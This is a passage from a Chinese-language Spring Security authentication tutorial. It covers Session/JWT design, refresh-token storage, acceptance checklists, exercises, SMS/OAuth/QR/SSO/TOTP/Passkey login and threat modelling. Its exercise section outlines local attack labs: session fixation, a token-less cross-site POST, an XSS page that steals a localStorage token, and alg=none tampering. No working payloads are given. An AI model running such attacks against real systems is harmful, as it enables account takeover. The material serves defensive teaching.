//   /api 调试时不会误触 web 链的 302 跳转; /app 不会吃到 Bearer 逻辑
//   "不混合"(正文)的可验证形态: 两链配置文件可独立 diff/独立测试
```

## 150. Session 模式功能

- 用户名密码登录。
- Session Fixation 防护。
- Redis 共享 Session。
- CSRF Token。
- Secure/HttpOnly/SameSite Cookie。
- 并发设备列表与单设备注销。
- 管理员强制下线。

实例：功能清单到章节实现的“装配序”（按依赖关系排序）。

```text
装配序(每步建在前步之上):
① 35节依赖 + 36节 SecurityFilterChain(基础链)
② 38节 DatabaseUserDetailsService + 8节 PasswordEncoder(登录可用)
③ 40节 fixation 默认策略(24节实验验收: 登录前后 ID 变化)
④ 42节 spring-session-data-redis(33节双实例实验验收)
⑤ 14节 Cookie 全家桶配置(131节②测试锁定)
⑥ 47节 CSRF(132节四用例)
⑦ 30节 DeviceSessionService(设备列表+踢出)
⑧ 管理员强制下线 = ⑦ 的权限版(hasRole('ADMIN') + 调 kick + 137节审计事件)
→ 8 步对应 8 组测试; 每步的"验收实验"都在前文 — 项目即复习
```

## 151. JWT 模式功能

- 短 Access JWT。
- 非对称签名与 JWK Set。
- issuer/audience/time/type 验证。
- Opaque Refresh Token 哈希存储。
- Refresh Rotation 与 reuse detection。
- 单设备/全设备撤销。
- 权限和对象级授权。

实例：核心三件（签发/验证/刷新）的“文件地图”（前文代码的索引页）。

```text
auth.example.com(认证服务, 教学自建 98节):
  TokenController.login        → 98节 JwtEncoder 签发(5min AT)
  RefreshController.refresh    → 102节 完整实现(轮换+重用检测+family)
  JwksController               → 55节 公钥发布(/oauth2/jwks)
  LogoutController             → 104节 JWT 版(revokeFamily+denylist)

task-api(资源服务器):
  application.yml              → 91节 issuer-uri + audiences
  jwtSecurity Chain            → 92节(STATELESS+scope 授权)
  TokenValidators              → 95节三合一(aud/typ/tenant) + 77节版本检查
  JwtAuthenticationConverter   → 94节双轨(scope+roles)

数据层(152节表):
  users(token_version/credentials_changed_at)
  refresh_sessions(family_id/token_hash/used_at/revoked_at)

测试锚点: 133节坏Token表 + 134节refresh用例 — 两表全绿=功能达成
```

## 152. 推荐数据表

```text
users
├── id
├── username
├── password_hash
├── status
├── credentials_changed_at
└── token_version

refresh_sessions
├── id / family_id
├── user_id
├── token_hash
├── expires_at
├── used_at
├── revoked_at
├── device_info
└── created_at
```

只保存 Refresh Token 的安全哈希，不保存可直接使用的明文。

实例：两张表的完整 DDL + 关键索引设计（含每个索引服务的查询）。

```sql
CREATE TABLE users (
    id BIGINT PRIMARY KEY AUTO_INCREMENT,
    username VARCHAR(64) NOT NULL UNIQUE,          -- 登录查询
    password_hash VARCHAR(100) NOT NULL,            -- {bcrypt}...
    status VARCHAR(16) NOT NULL DEFAULT 'ACTIVE',   -- ACTIVE/BANNED/...
    credentials_changed_at TIMESTAMP(3) NULL,       -- 63节用法②
    token_version INT NOT NULL DEFAULT 0            -- 77节
);

CREATE TABLE refresh_sessions (
    id BIGINT PRIMARY KEY AUTO_INCREMENT,
    family_id CHAR(36) NOT NULL,                    -- 一次登录一条链(79节)
    user_id BIGINT NOT NULL,
    token_hash CHAR(64) NOT NULL,                   -- SHA-256(十六进制64)  哈希!
    expires_at TIMESTAMP(3) NOT NULL,
    used_at TIMESTAMP(3) NULL,                      -- 非空=已轮换过(70节重用判据)
    revoked_at TIMESTAMP(3) NULL,
    device_info VARCHAR(200) NULL,
    created_at TIMESTAMP(3) NOT NULL,
    UNIQUE KEY uk_refresh_hash (token_hash),        -- 刷新端点: 按哈希点查(102节)
    KEY idx_family (family_id),                     -- 连坐撤销: WHERE family_id=? 
    KEY idx_user_active (user_id, revoked_at)       -- 设备列表: 79/30节
) ;
-- 索引即查询说明书: 三条索引对应该服务的全部三种读法
-- "不存明文"(正文)的机理: 泄露库 → 攻击者拿哈希 ≠ 拿 Token(无法提交刷新)
```

## 153. 验收标准

- 密码使用现代 PasswordEncoder。
- 所有认证通信 HTTPS。
- 浏览器凭据不在 localStorage。
- Session 登录后 ID 轮换。
- Cookie 属性符合部署拓扑。
- Cookie 认证修改请求有 CSRF 防护。
- JWT 固定算法并验证 iss/aud/exp/nbf/type。
- Access 短期，Refresh 轮换且可撤销。
- 401 与 403 正确区分。
- 对象级越权被阻止。
- 日志无密码、Cookie、完整 Token。
- 密钥和秘密支持轮换。

实例：十二条标准的“逐条验收动作”（演示日的 checklist 脚本）。

```bash
# ① 密码器: DB 里 password_hash 全部 {bcrypt} 前缀(SQL 断言, 130节测试同源)
# ② HTTPS: 部署环境证书有效(本地: 自签+信任); HTTP 请求被拒/重定向
# ③ 无 localStorage: DevTools → Application → Local Storage → 空(22/72节)
# ④ Session ID 轮换: 131节①测试绿
# ⑤ Cookie 属性: 131节② allOf 断言绿
# ⑥ CSRF: 132节四用例绿
# ⑦ JWT 验证: 133节坏Token表全 401(含 typ)
# ⑧ 短AT+轮换: 134节 reuse 用例绿 + AT exp≤5min(51节命令读 exp)
# ⑨ 401/403: 1节四连 curl 重放全对
# ⑩ 越权: bob 改 alice 任务 → 403(109节+135节用例)
# ⑪ 日志: 136节⑤日志扫描测试绿
# ⑫ 密钥轮换: 78节日程跑一遍(双 key 过渡期零 401)
# 演示日加演"故障秀"(教学完整性): 
#   kill Redis → fail-closed 503 / 偷 RT → 重用检测触发+告警(140节)
```

---

# 二十三、练习题

## 154. Session 练习

1. 观察登录前后 JSESSIONID/SESSION 变化。
2. 调整 SameSite 并测试跨站请求。
3. 用 Redis 保存 Session，关闭一个应用实例后继续访问。
4. 实现最大并发会话和设备踢出。

实例提示：

```text
1: 24节 curl 双 jar 对照; 顺手抓"格式错误的ID"(23节)看服务器怎么拒
2: 17节攻击页(本地) + 三档属性矩阵重跑 — 画出自己的行为表
3: 33节 compose 双 app + nginx 轮询; 验收指标: kill 一实例零 401
4: 41节 maximumSessions 两值对照 + 30节 DeviceSessionService;
   验收: Chrome 登录后 Firefox 登录 → Chrome 下次请求 401(被踢版)
```

## 155. JWT 练习

1. 手工 Base64Url 解码 JWT，证明 payload 非加密。
2. 篡改 role 并验证签名失败。
3. 测试错误 issuer 和 audience。
4. 完成 RSA key rotation，保证过渡期间新旧 Token 可验证。

实例提示：

```text
1: 51节 shell 命令原样可用 — 把自己签发的 Token 三段拆开贴进笔记
2: 53节实验: 解码→改sub→重编码→旧签名拼接 → curl 401;
   延伸: 把 alg 改 none 再试(56节剧本亲手跑)
3: 60/61节场景复现: 测试环境 iss 打生产(修复前后各一次); 
   A 服务的 aud 打 B 服务 → audiences 配置拦截
4: 78节日程: D-1 发新公钥 → D0 切签发 → 双 Token 并存验证全绿 → D+1 撤旧 key
   关键观察: JWKS 内容的时间线(97节缓存与"unknown kid")
```

## 156. Refresh 练习

1. 实现 opaque Refresh Token 哈希存储。
2. 实现 Rotation。
3. 并发使用同一 Refresh，检测重用并撤销 family。
4. 实现单设备和全部设备注销。

实例提示：

```text
1: 152节 DDL + sha256 存储; 验收: 库里无明文(grep 不到签出的值)
2: 102节代码补全 used_at 逻辑 — 70节时序逐步 curl 演示
3: 134节 reuse 用例: "贼"与"正版"两个 jar 模拟 — 观察连坐与安全事件
4: 79节 logoutDevice + 80节 logoutEverywhere;
   验收矩阵: 撤设备A → A 的 refresh 401, B 正常; 全撤 → 全 401 + 版本推进(存量AT失效)
```

## 157. 攻击练习

1. 复现 Session Fixation 并验证框架修复。
2. 构造无 CSRF Token 的跨站 POST。
3. 演示 localStorage Token 被 XSS 读取的风险（仅本地实验）。
4. 尝试将 ID Token 用作 Access Token，并通过 audience/type 验证拒绝。

实例提示：

```text
1: 28节剧本: 手工预置 SID(修改 cookie) → 登录 → 
   框架版: ID 已变(24节) / none() 版(临时改配置): 复现攻击成功 — 对比出报告
2: 44节攻击页 + 132节测试: 无 Token 403; 加 Token 200 — 电文贴进笔记
3: 22节一行 fetch 的"steal"页(本地双端口模拟); 
   对照 HttpOnly 方案同页面偷不到 — 截图两份
4: 66节: 用 OIDC 沙箱(或测试签发器造 typ=JWT aud=front 的 Token)打 /api → 
   95节验证器(aud+typ)的 401 描述 — 理解"两道隔离都在工作"
⚠ 全部练习仅限本地隔离环境(教程头部红线) — 产出物是"攻击-防护"对照报告
```

---

# 二十四、复习清单

完成后应能解释并实践：

- 认证、授权、Session 管理的区别。
- PasswordEncoder、Salt、哈希升级和暴力破解防护。
- Secure、HttpOnly、SameSite、Domain、Path。
- 为什么不应把凭据存 localStorage。
- Session 创建、恢复、超时、轮换和注销。
- Session Fixation 与 Session Hijacking。
- 单机、粘性、Redis 共享 Session 的取舍。
- CSRF 原理和 Cookie 认证为何需要 Token。
- JWT 三段结构和 Base64Url 非加密。
- HMAC 与非对称签名差异。
- alg/kid 攻击与算法白名单。
- iss、aud、exp、nbf、iat、jti 的验证。
- Access/Refresh Token 的职责。
- Refresh Rotation 和重用检测。
- JWT 撤销、denylist、版本与 key rotation。
- Opaque Token 与 JWT 的取舍。
- OAuth 2.0、OIDC、ID Token 与 Access Token 的区别。
- Spring Security Session/Resource Server 的过滤器链。
- RBAC、Scope、方法授权和对象授权。
- CORS、CSRF、XSS 的不同边界。
- Session、JWT、BFF 的选型原则。

实例：自测三问法（每条清单项都能这样拷问自己）。

```text
对任意一条(例: "Refresh Rotation 和重用检测"):
① 机理: 能画出 70 节的完整时序(含盗用分支与连坐)?
② 实现: 能不看书写出 102 节的关键段(used_at 判断+revokeFamily)?
③ 边界: 能说出"为什么正版会被连坐"和"并发刷新要不要宽限"(146节)?
三问全过 → 划掉; 任一卡壳 → 回对号章节重做实例
```

# 二十五、十周学习计划

| 周次 | 内容 | 实践产出 |
|---|---|---|
| 第 1 周 | HTTP、认证、密码、Cookie | 安全登录基础 |
| 第 2 周 | Session 生命周期与攻击 | 单机 Session 登录 |
| 第 3 周 | Spring Security Session、CSRF | 完整浏览器登录 |
| 第 4 周 | Redis Session、并发会话 | 多实例 Session |
| 第 5 周 | JWT/JWS/Claims/密钥 | JWT 验证器实验 |
| 第 6 周 | Resource Server、权限映射 | JWT API |
| 第 7 周 | Refresh Rotation、撤销 | Token Session 系统 |
| 第 8 周 | OAuth/OIDC/BFF、Opaque Token | 架构对比报告 |
| 第 9 周 | 攻击测试、CORS、安全监控 | 安全测试套件 |
| 第 10 周 | 综合项目与故障演练 | 双模式认证系统 |

实例：每周与本文章节的对号表（“实践产出”做哪几节的实例）。

```text
第1周: 1-6节电文 + 7-12节哈希/限流 + 14-22节 Cookie 矩阵
      产出: 带完整 Cookie 属性的登录页 + 130节密码测试类
第2周: 23-34节 → 24节轮换实验 + 28节剧本 + 32节双实例掉线复现
第3周: 35-49节 → 43节JSON登录 + 47节SPA CSRF + 132节四用例
第4周: 42节 + 30/41节 → 双实例零401 + 设备踢出演示
第5周: 51-57节 → 51节shell拆解 + 53/56节篡改 + 55节双密钥
第6周: 90-98节 → 92节验收矩阵 + 94节双轨Converter + 133节坏Token表
第7周: 67-80节 → 102节完整刷新器 + 76/77节撤销双方案 + 134节用例
第8周: 81-89节 → 84节选型三问 + 88节PKCE握手图 + 89节BFF分工图
第9周: 111-140节 → 136节看门狗测试 + 137节事件流 + 140节告警表
第10周: 149-153节 → 双模式项目 + 153节12条验收逐项打钩 + 故障秀
```

每天两小时建议：30 分钟学习协议，60 分钟实现/测试，20 分钟查看 Cookie、Filter Chain 和安全日志，10 分钟复盘。掌握认证的标准不是“能返回 Token”，而是能说明凭据在哪里、如何失效、被盗后损失多大、浏览器会自动做什么，以及每个请求怎样完成认证和授权。

---

# 二十六、多种登录方式与二次认证

> 本章从原 JWT 与 Web 认证文档整合。通用 Cookie、Session、JWT、刷新和撤销机制使用前文，不再重复实现一套自定义 JWT Filter。以下旧 Spring Security 6 示例需按依赖版本编译验证；主线资源服务器仍优先使用框架验证器。

## 2. 短信验证码登录

### 2.1 流程设计

```mermaid
flowchart TD
    A[输入手机号] --> B{人机校验通过?}
    B -->|否| X[拒绝]
    B -->|是| C{手机号 / IP / 设备频控通过?}
    C -->|否| X
    C -->|是| D[生成随机验证码]
    D --> E[(Redis<br/>验证码 + TTL + 错误次数)]
    D --> F[短信服务商发送]
    G[提交手机号 + 验证码] --> H{Lua 原子校验}
    E --> H
    H -->|错误 / 过期| X
    H -->|成功并删除| I[查找或创建用户]
    I --> J[执行风控 / MFA]
    J --> K[签发会话]
```

### 2.2 发送端：频控（防短信轰炸，成本杀手）

```java
public void sendCode(String mobile) {
    // ① 60 秒内只能发 1 条（Lua 保证判断+写入原子性）
    Boolean ok = redis.execute(SEND_LIMIT_SCRIPT, List.of("sms:limit:" + mobile));
    if (!ok) throw new BizException("发送太频繁，请 1 分钟后再试");
    // ② 每日上限 10 条
    // 计数与首次设置 TTL 必须在一个 Lua 脚本中执行；见本章后续原子计数模板。
    Long cnt = redis.execute(ATOMIC_COUNTER_SCRIPT,
            List.of("sms:cnt:" + mobile + ":" + today()), "86400");
    if (cnt > 10) throw new BizException("今日发送次数已达上限");

    String code = String.format("%06d", new SecureRandom().nextInt(1_000_000));
    redis.opsForValue().set("sms:code:" + mobile, code, 5, TimeUnit.MINUTES);
    smsClient.send(mobile, "您的验证码是 " + code + "，5 分钟内有效");
}
```

### 2.3 校验端：Lua 原子"校验 + 删除"（防重放）

```lua
-- KEYS[1]=验证码 key，KEYS[2]=尝试次数 key；ARGV[1]=待校验值
-- Cluster 中两 key 必须使用同一 hash tag，并绑定手机号/用途/本次 challenge。
local code = redis.call('GET', KEYS[1])
local ttl = redis.call('PTTL', KEYS[1])
if not code or ttl <= 0 then return -2 end
local attempts = tonumber(redis.call('GET', KEYS[2]) or '0')
if attempts >= 5 then
    redis.call('DEL', KEYS[1], KEYS[2])
    return -1
end
if code ~= ARGV[1] then
    local failures = redis.call('INCR', KEYS[2])
    redis.call('PEXPIRE', KEYS[2], ttl) -- 不重新延长验证码有效期
    if failures >= 5 then
        redis.call('DEL', KEYS[1], KEYS[2])
        return -1
    end
    return 0
end
redis.call('DEL', KEYS[1], KEYS[2]) -- 校验成功后同时消费与清理
return 1
```

### 2.4 安全要点
- 验证码**一次性**：用后即删，杜绝 5 分钟内重复使用（重放）；
- 错误次数限制（≥5 次作废），防暴力枚举 6 位码；
- 发送前置人机校验 + 频控，防短信轰炸（一条短信几分钱，这是真金白银的防线）；
- 手机号属于个人信息：日志脱敏（`138****5678`）。

## 3. OAuth2 第三方登录（微信 / GitHub）

严格来说，OAuth 2.0 是“授权”框架，不等于登录协议；支持身份层时优先使用 OpenID Connect（OIDC），并以 ID Token 的 `iss + sub` 识别用户。GitHub 等非 OIDC 提供方通常通过 OAuth Access Token 调用用户信息 API，再用提供方返回的稳定用户 ID 建立本地绑定。

### 3.1 授权码模式完整流程

```mermaid
sequenceDiagram
    participant B as 浏览器
    participant C as 你的客户端 / 后端
    participant A as 授权服务器
    participant API as 第三方用户信息 API
    B->>C: 点击第三方登录
    C->>C: 生成 state、code_verifier<br/>保存本次事务
    C-->>B: 302 到授权端<br/>state + code_challenge(S256)
    B->>A: 登录并确认授权
    A-->>B: 302 callback?code=...&state=...
    B->>C: 携带 code 与 state
    C->>C: 一次性校验 state
    C->>A: code + code_verifier + redirect_uri<br/>机密客户端再做客户端认证
    A-->>C: 第三方 access token / OIDC tokens
    C->>API: 用第三方 access token 查询资料
    API-->>C: provider subject / 昵称 / 头像
    C->>C: 查绑定、创建或合并本地账号
    C-->>B: 签发本系统会话
```

### 3.2 每一步的安全要点（面试重点）

| 元素 | 作用 | 防什么 |
|---|---|---|
| **state** | 绑定发起浏览器与回调事务，一次性校验 | 登录 CSRF、请求串线 |
| **PKCE** | `code_verifier` 只由发起客户端持有，授权端校验其 S256 challenge | 授权码拦截与注入 |
| **code** | 一次性、短时有效，并绑定 client 与 redirect URI | code 长期重放 |
| **client_secret / 私钥** | 机密客户端认证凭据，只存在后端 | 冒充你的客户端换 token |
| **redirect_uri** | 必须与第三方注册的完全一致 | 授权码被劫持到攻击者站点 |

按 OAuth 2.0 Security BCP（RFC 9700），公共客户端必须使用 PKCE；机密客户端也推荐使用。重定向 URI 应做精确匹配，不能提供任意跳转的 open redirector。

### 3.3 代码骨架

```java
public LocalTokenPair githubCallback(String code, String state) {
    // 发起阶段保存：state -> {codeVerifier, redirectUri, browserBinding}，TTL 5 分钟
    String key = "oauth:txn:" + state;
    String json = redis.opsForValue().getAndDelete(key); // 一次性消费，防回调重放
    if (json == null) {
        throw new OAuth2AuthenticationException("invalid_state");
    }
    OAuthTransaction tx = objectMapper.readValue(json, OAuthTransaction.class);

    // code 换 token：PKCE verifier、redirect_uri 必须与发起阶段完全一致
    ProviderToken token = github.exchangeCode(
            code, tx.codeVerifier(), tx.redirectUri(), clientCredentials);

    ProviderProfile profile = github.loadProfile(token.accessToken());
    String providerSubject = profile.id();

    // 绑定表唯一键：(provider, provider_subject)
    User user = oauthBindService.findOrCreate(
            "GITHUB", providerSubject, profile);

    // 第三方 token 只用于第三方 API，不直接当成本系统 access token
    return localSessionService.issue(user.getId());
}
```

### 3.4 账号绑定策略（真实系统必考的设计点）

- 绑定表：`user_oauth(provider, open_id, user_id)`，一个账号可绑多个第三方；
- 微信多应用（公众号+小程序+APP）用 **unionid** 识别同一用户，openid 只在单应用内唯一；
- 首次登录可创建受限账号并引导补充手机号；**不能仅凭第三方返回的同邮箱/手机号自动合并账号**。合并前必须确认属性已由可信提供方验证，并要求用户对现有账号重新认证，防止账号接管与手机号回收问题。

### 3.5 OAuth2 四种授权模式（了解 + 面试）

| 模式 | 场景 | 现状 |
|---|---|---|
| **授权码 + PKCE** | Web、SPA、移动端 | ✓ 默认首选；公共客户端必须使用 |
| 仅授权码，无 PKCE | 受控的机密客户端存量系统 | △ 新设计也建议加 PKCE |
| 隐式模式 | 纯前端从 URL 片段拿 token | ✗ 不应使用 |
| 密码模式 | 用户把密码交给 OAuth 客户端 | ✗ 不应使用 |
| 客户端凭证模式 | **服务间调用**（无用户参与） | ✓ 微服务常用 |

## 4. 扫码登录（网页版微信模式）

### 4.1 角色与时序

```mermaid
sequenceDiagram
    participant P as PC 浏览器
    participant S as 认证服务
    participant R as Redis
    participant M as 已登录手机 APP
    P->>S: 创建二维码会话
    S->>R: qr:{id}=WAITING，TTL 120s
    S-->>P: 二维码内容 = 随机 id + 绑定信息
    P->>S: SSE / 轮询状态
    M->>S: 扫码 id + APP access token
    S->>R: WAITING → SCANNED，绑定 userId
    S-->>P: SCANNED，提示等待手机确认
    M->>S: 用户确认登录
    S->>R: SCANNED → CONFIRMED<br/>生成一次性 exchange code
    S-->>P: CONFIRMED + code
    P->>S: POST code 换本机新会话
    S->>R: 原子消费 code
    S-->>P: PC 专属双 Token / Session
```

### 4.2 Redis 结构与状态机

```text
qr:{uuid} = {"status":"WAITING"}                    # 生成后，TTL 120s
qr:{uuid} = {"status":"SCANNED","userId":1001}      # APP 扫码
qr:{uuid} = {"status":"CONFIRMED","code":"a1b2c3"}  # APP 确认
tmpcode:{a1b2c3} = 1001                             # TTL 60s，一次性
```

```mermaid
stateDiagram-v2
    [*] --> WAITING: 创建二维码
    WAITING --> SCANNED: 已登录 APP 扫码
    SCANNED --> CONFIRMED: 用户在手机确认
    CONFIRMED --> CONSUMED: PC 原子消费 code
    WAITING --> EXPIRED: TTL 到期
    SCANNED --> EXPIRED: TTL 到期
    CONFIRMED --> EXPIRED: code 到期
    CONSUMED --> [*]
    EXPIRED --> [*]
```

### 4.3 为什么经过一次性 code，而不直接在轮询里返回 token？

短效一次性 code 把浏览器事务与最终会话签发分开，并在兑换时校验发起方绑定。但 GET 响应体并不会天然进入浏览器历史，POST 也不会天然免于日志或缓存。状态和兑换接口都应使用 TLS、Cache-Control: no-store、日志脱敏及请求级授权；仅改变 HTTP 方法并不能保护凭证。

### 4.4 安全要点
- uuid / code 用 `SecureRandom`（≥128bit 随机），短有效期 + 一次性；
- 扫码、确认接口**必须校验 APP 端登录态**（JWT），否则任何人扫了都能登录；
- 确认页向用户展示登录地点/设备信息，防"偷扫"；
- 轮询可升级为 WebSocket / SSE，降低服务端空轮询压力。

## 5. SSO 单点登录

目标：一次登录，访问公司所有系统（OA、邮箱、CRM…）都免登录。

### 5.1 两个层次

- **同顶级域名**（oa.example.com / mail.example.com）：认证中心把 Cookie 种在 `.example.com`，天然共享，简单；
- **跨域名**：Cookie 带不过去 → 需要**票据中转**，经典方案 CAS，现代方案 OIDC（OAuth2 + JWT）。

### 5.2 CAS 流程（理解 SSO 的钥匙）

```mermaid
sequenceDiagram
    participant U as 浏览器
    participant A as 子系统 A
    participant S as 认证中心
    participant B as 子系统 B
    U->>A: 访问受保护资源
    A-->>U: 302 到认证中心，携带 A 回调地址
    U->>S: 登录
    S-->>U: 设置认证中心 TGC Cookie<br/>302 回 A?ticket=ST-1
    U->>A: ticket=ST-1
    A->>S: 后端校验一次性 ticket
    S-->>A: 用户身份
    A-->>U: 建立 A 的局部会话
    U->>B: 首次访问 B
    B-->>U: 302 到认证中心
    U->>S: 自动携带 TGC Cookie
    S-->>U: 无需输密码，302 回 B?ticket=ST-2
    U->>B: ticket=ST-2
    B->>S: 后端校验 ticket
    B-->>U: 建立 B 的局部会话
```

三个核心对象：
- **TGC**（认证中心 Cookie）：全局会话，是"免登录"的关键；
- **ticket（ST）**：一次性票据，子系统拿它向认证中心换用户信息；
- 局部会话：各子系统自己的 Session/JWT。

登出：认证中心销毁 TGC，并逐个通知子系统销毁局部会话（单点登出 SLO），否则"登出了 A，B 还活着"。

### 5.3 JWT 时代的 SSO 变体（微服务主流）

现代浏览器 SSO 通常使用 **OpenID Connect Authorization Code + PKCE**：各子系统重定向到统一身份提供方，后端用 code 换取 ID Token 与 Access Token，再建立自己的局部会话。ID Token 证明“用户在客户端完成了认证”，Access Token 用于调用资源 API；两者 `aud`、用途和校验规则不同，不能互换。注销还需设计身份提供方会话、各子系统局部会话和 token 的协同失效。

## 6. 手机号一键登录（本机号码认证）

APP 内"一键登录"（三大运营商能力，微信小程序对应 `getPhoneNumber`）：

```
① APP 启动 → 运营商 SDK 预取号：本机 SIM 手机号掩码（138****5678）
② 用户点击"本机号码一键登录"
③ SDK 向运营商换取一次性授权 token
④ 你的后端拿 token 调运营商接口 → 换出真实手机号
⑤ 查/建账号 → 签发本系统 JWT
```

优点：免密、体验最好、手机号真实可靠；前提：用户手机插着 SIM 卡、走运营商蜂窝网络（或 WiFi 辅助取号）。

## 7. MFA 两步验证（TOTP 动态口令）

"密码（你知道的）+ 动态码（你持有的）"，第二因子大幅提升安全性。TOTP = RFC 6238，即 Google Authenticator 的原理。

### 7.1 原理

```
绑定：服务端生成随机密钥 K（一次性），转成 otpauth:// 二维码，用户用 APP 扫码保存 K
使用：动态码 = TOTP(K, 当前时间窗口)
      服务端和验证器 APP 各自独立计算：counter = floor(unix_timestamp / 30s)
      同一个 K、同一个 30 秒 → 算出同一个 6 位数字
```

### 7.2 实现（dev.samstevens.totp 库）

```java
// 绑定：生成密钥与二维码
String secret = new DefaultSecretGenerator().generate();      // 用 KMS 信封加密后存储
String qrUri = new QrData.Builder().label("myapp:zhangsan")
        .secret(secret).issuer("MyApp").build().getUri();     // 前端渲染二维码

// 登录第二步：校验 6 位动态码（容忍 ±1 个 30s 时钟窗口）
CodeVerifier verifier = new DefaultCodeVerifier(
        new DefaultCodeGenerator(), new SystemTimeProvider());
boolean ok = verifier.isValidCode(savedSecret, input6Digits);
```

防重放：同一个时间窗口的码只能用一次 → Redis 记 `mfa:used:{userId}:{counter}`，命中即拒绝。

TOTP secret 能生成未来所有验证码，不能像密码那样做不可逆哈希；应使用 KMS/密钥服务信封加密、严格限制解密权限。绑定时先要求近期重新认证，用户成功输入一次 TOTP 后再激活。恢复码使用强随机值、每个只能用一次，服务端只保存 hash。

## 8. Passkey / WebAuthn（抗钓鱼公钥认证）

Passkey 基于 WebAuthn：私钥留在设备或凭据提供商中，服务端只保存公钥。凭据绑定 Relying Party ID 与 Origin，能抵抗传统密码钓鱼，并避免服务端密码库泄露后被离线破解。

### 8.1 注册与登录流程

```mermaid
sequenceDiagram
    participant B as 浏览器
    participant S as 服务端 / RP
    participant A as 认证器<br/>设备 / 安全密钥
    B->>S: 请求注册 options（用户已完成近期认证）
    S-->>B: challenge + rpId + user + policy
    B->>A: navigator.credentials.create(options)
    A->>A: 用户验证并生成密钥对
    A-->>B: credentialId + publicKey + attestation
    B->>S: 提交注册响应
    S->>S: 校验 challenge、origin、rpIdHash、签名并保存公钥
    Note over B,S: 后续登录
    B->>S: 请求认证 options
    S-->>B: 新的一次性 challenge
    B->>A: navigator.credentials.get(options)
    A-->>B: assertion + signature
    B->>S: 提交 assertion
    S->>S: 校验 challenge、origin、rpIdHash、签名、用户验证
    S-->>B: 建立本系统会话
```

### 8.2 Spring Security 配置骨架

Spring Security 6.5+ 提供 WebAuthn/Passkey 支持：

```xml
<dependency>
    <groupId>org.springframework.security</groupId>
    <artifactId>spring-security-webauthn</artifactId>
</dependency>
```

```java
@Bean
SecurityFilterChain passkeySecurity(HttpSecurity http) throws Exception {
    return http
            .formLogin(Customizer.withDefaults())
            .webAuthn(webAuthn -> webAuthn
                    .rpId("example.com")
                    .allowedOrigins("https://example.com"))
            .authorizeHttpRequests(auth -> auth
                    .requestMatchers("/webauthn/**").authenticated()
                    .anyRequest().permitAll())
            .build();
}
```

生产系统还要使用 JDBC/自定义仓库持久化凭据，并设计凭据昵称、最后使用时间、撤销、丢失设备恢复和多凭据管理。

### 8.3 设计要点

- `challenge` 必须高熵、短效、一次性并绑定本次浏览器事务；
- 严格校验 Origin 与 RP ID，不能仅验证签名；
- 注册新 Passkey 属于高风险操作，要求已有会话近期重新认证或使用现有强因子；
- 支持用户登记多个 Passkey，避免单设备丢失导致账号永久不可恢复；
- 同步型 Passkey 与设备绑定型凭据的安全属性不同，应按业务风险决定是否要求 attestation；
- Passkey 解决认证，不替代授权、会话撤销、审计和异常行为检测。

---

# 二十七、认证系统设计方法与商城业务实战

本部分回答“拿到需求后怎样设计”，而不是继续堆 API。认证系统的设计对象不是一个 `/login` 接口，而是完整的身份生命周期：注册、登录、升阶认证、授权、刷新、设备管理、找回、注销、风控、审计与密钥轮换。

## 1. 七步设计法

```mermaid
flowchart LR
    A[1. 业务与风险分级] --> B[2. 资产、主体与信任边界]
    B --> C[3. 认证强度与登录方式]
    C --> D[4. 会话与 Token 生命周期]
    D --> E[5. 授权与数据边界]
    E --> F[6. 失败、恢复与审计]
    F --> G[7. 测试、监控与演练]
```

### 1.1 业务与风险分级

先列业务动作，而不是先争论 Session 还是 JWT：

| 动作 | 资产价值 | 示例认证要求 | 示例授权要求 |
|---|---|---|---|
| 浏览公开商品 | 低 | 匿名 | 无 |
| 查看自己的订单 | 中 | 已登录 | `order.user_id == 当前用户` |
| 修改收货地址 | 中高 | 已登录，必要时近期认证 | 只能改自己的地址 |
| 修改密码 / 绑定手机 | 高 | 重新输入密码或 MFA | 当前账号 |
| 提现 / 大额支付 | 很高 | MFA + 风险校验 + 交易确认 | 余额、限额与风控共同决策 |
| 管理后台批量导出 | 很高 | 企业 SSO + MFA | 管理员角色 + 数据范围 + 审计 |

这一步的产物是“认证保障等级”和允许的失败方式。例如商品页面可匿名降级，提现在认证依赖不可用时必须拒绝，不能 fail-open。

### 1.2 主体、凭证与会话分开建模

- **主体（Principal）**：人、服务账号、设备或外部合作方。
- **身份（Identity）**：手机号、用户名、GitHub subject、企业员工号，是主体的登录入口。
- **凭证（Credential）**：密码 hash、Passkey 公钥、TOTP secret、客户端私钥。
- **会话（Session）**：一次设备登录的可撤销生命周期。
- **令牌（Token）**：会话或授权的短期证明，不等于用户本身。

把这些对象混成一张 `user` 表，会导致账号绑定、换手机号、多设备下线和企业 SSO 很难演进。

## 2. 信任边界与威胁建模

```mermaid
flowchart LR
    U[不可信浏览器 / APP] -->|TLS| E[边缘网关 / BFF]
    E --> A[认证服务]
    E --> API[业务 API]
    A --> DB[(用户与会话数据库)]
    A --> R[(Redis 临时状态 / 撤销)]
    A --> K[KMS / 签名密钥]
    A --> IDP[外部 OIDC / 短信服务商]
    API --> BDB[(业务数据库)]
    subgraph 受控服务网络
      E
      A
      API
      DB
      R
      K
      BDB
    end
```

设计时对每条跨边界数据流问六个问题：

1. 谁可以发起？来源能否伪造？
2. 传输是否机密、完整、抗重放？
3. 接收方验证了哪些字段，哪些只是“相信客户端说的”？
4. 凭证泄露后的爆炸半径与有效时间多大？
5. 失败时是拒绝、降级还是重试？
6. 事后能否通过日志回答“谁、何时、从哪里、做了什么”？

### 2.1 常见威胁 → 控制措施

| 威胁 | 典型路径 | 关键控制 |
|---|---|---|
| 凭证填充 | 使用其他网站泄露的账号密码批量尝试 | IP/账号/设备多维限流、MFA、泄露密码检测、异常登录通知 |
| 用户枚举 | 登录、注册、找回接口返回不同错误 | 统一外部提示与相近耗时，详细原因仅写内部审计 |
| Session Fixation | 攻击者预先固定 sessionId | 登录成功后更换 Session ID |
| CSRF | 浏览器自动携带 Cookie 发起危险请求 | SameSite、CSRF Token、Origin 校验、危险操作二次确认 |
| XSS 窃取 Token | 注入脚本读取 localStorage | HttpOnly Cookie、CSP、输出编码、依赖治理 |
| JWT 替换 | 把别的系统或别的 token 类型拿来使用 | 校验 alg、iss、aud、typ、用途与 key |
| Refresh 重放 | 窃取长效 refresh token 后反复换新 | 旋转、token family、重放检测、设备会话撤销 |
| IDOR / BOLA | 改 URL 中的订单 ID 读取他人数据 | 服务端对象归属校验，绝不只校验“已登录” |
| 伪造内部头 | 绕过网关直连服务，提交 X-User-Id | 网关删外部头、网络隔离、mTLS/内部签名 |
| 密钥泄露 | 仓库、镜像、日志中出现密钥 | KMS、最小权限、轮换、secret scanning、应急吊销 |

## 3. 把登录设计成状态机

```mermaid
stateDiagram-v2
    [*] --> ANONYMOUS
